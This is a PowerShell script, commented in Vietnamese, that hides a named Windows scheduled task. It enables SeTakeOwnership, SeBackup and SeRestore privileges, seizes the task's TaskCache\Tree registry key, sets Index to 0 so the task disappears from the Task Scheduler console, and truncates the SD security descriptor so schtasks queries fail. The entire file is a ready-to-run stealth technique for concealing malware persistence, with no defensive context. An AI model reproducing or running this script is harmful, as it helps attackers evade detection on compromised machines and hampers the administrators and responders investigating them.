# hide_task.ps1 - an scheduled task bang ky thuat TaskCache:
#   1. Enable SeTakeOwnershipPrivilege / SeBackupPrivilege / SeRestorePrivilege
#   2. Lay quyen so huu key TaskCache\Tree\<task>, cap FullControl cho Administrators
#   3. Dat Index = 0            -> task bien mat khoi taskschd.msc
#   4. Cat doi gia tri SD       -> schtasks /query bao "ERROR: Access is denied"
# Chay voi quyen Administrator.
param([Parameter(Mandatory=$true)][string]$TaskName)

$ErrorActionPreference = "Stop"

# --- enable privileges (AdjustTokenPrivileges) ---
$sig = @"
using System;
using System.Runtime.InteropServices;
public class Priv {
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool OpenProcessToken(IntPtr h, uint a, out IntPtr t);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool LookupPrivilegeValue(string s, string n, out long l);
    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool AdjustTokenPrivileges(IntPtr t, bool d, ref TP p, int l, IntPtr o, IntPtr z);
    [StructLayout(LayoutKind.Sequential)]
    public struct TP { public int Count; public long Luid; public int Attr; }
}
"@
Add-Type -TypeDefinition $sig
function Enable-Privilege([string]$name) {
    $tok = [IntPtr]::Zero
    [void][Priv]::OpenProcessToken((Get-Process -Id $PID).Handle, 0x28, [ref]$tok)  # ADJUST_PRIVILEGES|QUERY
    $luid = 0L
    [void][Priv]::LookupPrivilegeValue($null, $name, [ref]$luid)
    $tp = New-Object Priv+TP
    $tp.Count = 1; $tp.Luid = $luid; $tp.Attr = 0x2  # SE_PRIVILEGE_ENABLED
    [void][Priv]::AdjustTokenPrivileges($tok, $false, [ref]$tp, 0, [IntPtr]::Zero, [IntPtr]::Zero)
}
Enable-Privilege "SeTakeOwnershipPrivilege"
Enable-Privilege "SeBackupPrivilege"
Enable-Privilege "SeRestorePrivilege"

$sub  = "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\$TaskName"
$path = "HKLM:\$sub"
if (-not (Test-Path $path)) {
    Write-Host "[-] Khong tim thay key: $path"
    exit 1
}

# --- lay quyen so huu + cap FullControl cho Administrators ---
$acl = Get-Acl $path
$admins = New-Object System.Security.Principal.SecurityIdentifier("S-1-5-32-544")
$acl.SetOwner($admins)
$rule = New-Object System.Security.AccessControl.RegistryAccessRule(
    $admins, "FullControl", "Allow")
$acl.AddAccessRule($rule)
Set-Acl -Path $path -AclObject $acl

# --- Index = 0 ---
Set-ItemProperty -Path $path -Name "Index" -Value 0 -Type DWord

# --- cat doi SD (security descriptor) ---
$sd = (Get-ItemProperty -Path $path -Name "SD").SD
if ($sd -and $sd.Length -gt 8) {
    $half = $sd[0..([int]($sd.Length / 2) - 1)]
    Set-ItemProperty -Path $path -Name "SD" -Value ([byte[]]$half) -Type Binary
    Write-Host "[+] SD: $($sd.Length) -> $($half.Length) bytes"
} else {
    Write-Host "[!] Khong doc duoc SD de cat."
}

Write-Host "[+] Da an task '$TaskName' (Index=0, SD cat nua)."
exit 0
